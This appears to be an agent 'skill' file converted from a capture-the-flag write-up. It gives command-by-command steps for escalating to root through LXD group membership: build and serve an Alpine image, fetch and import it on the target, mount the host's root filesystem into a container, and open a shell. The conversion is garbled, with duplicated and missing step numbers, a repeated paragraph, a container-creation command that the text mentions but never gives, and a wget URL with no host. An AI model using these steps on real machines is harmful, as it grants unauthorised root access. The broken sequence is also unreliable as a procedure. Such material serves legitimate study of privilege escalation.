---
id: challenge-lxc-lxd-privilege-escalation-135aeb
name: lxc lxd privilege escalation
description: If you belong to the Lxd group, you may be able to the root privileges.
category: pwn
triggers: [lxc lxd privilege escalation, general, unknown, lxc, lxd, privilege, escalation]
tools: [wget, python, git]
artifacts: [.gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-6015ff5f8997
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# lxc lxd privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6015ff5f8997.json` (`TECH-7B8B15C022C53040`)
**Source validation:** `imported`

## When to use

- lxc lxd privilege escalation
- general
- Unknown

## Steps

### 1. 1. Check if You are in the Lxd Group

If you belong to the Lxd group, you may be able to the root privileges.

```bash
groups
id
```

### 2. 2. Check if Container Image Exists

List all images and check if a container image already exists. If there are not container, build a new image in your local machine. In remote machine, download the “alpine-*.tar.gz” and import it. After that, create a new container from the image. If you got the error “No storage pool found. Please create a new storage pool.”, initialize the lxd at first. Then create a new container as above command.

```bash
lxc image list
```

### 3. 2. Check if Container Image Exists (command 2)

List all images and check if a container image already exists. If there are not container, build a new image in your local machine. In remote machine, download the “alpine-*.tar.gz” and import it. After that, create a new container from the image. If you got the error “No storage pool found. Please create a new storage pool.”, initialize the lxd at first. Then create a new container as above command.

```bash
git clone  https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
sudo ./build-alpine
python3 -m http.server 8000
```

### 4. 2. Check if Container Image Exists (command 3)

List all images and check if a container image already exists. If there are not container, build a new image in your local machine. In remote machine, download the “alpine-*.tar.gz” and import it. After that, create a new container from the image. If you got the error “No storage pool found. Please create a new storage pool.”, initialize the lxd at first. Then create a new container as above command.

```bash
wget http://:8000/alpine-v3.17-x86_64-20221206_0615.tar.gz
lxc image import ./alpine-v3.17-x86_64-20221206_0615.tar.gz --alias testimage
lxc image list
```

### 5. 3. Mount the New Container to Root Directory

Now mount the host's / directory onto /mnt/root in the container you created.

```bash
lxc config device add testcontainer testdevice disk source=/ path=/mnt/root recursive=true
```

### 6. 5. Get a Shell

Check if you are root.

```bash
lxc exec testcontainer /bin/sh
```

### 7. 5. Get a Shell (command 2)

Check if you are root.

```bash
whoami
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
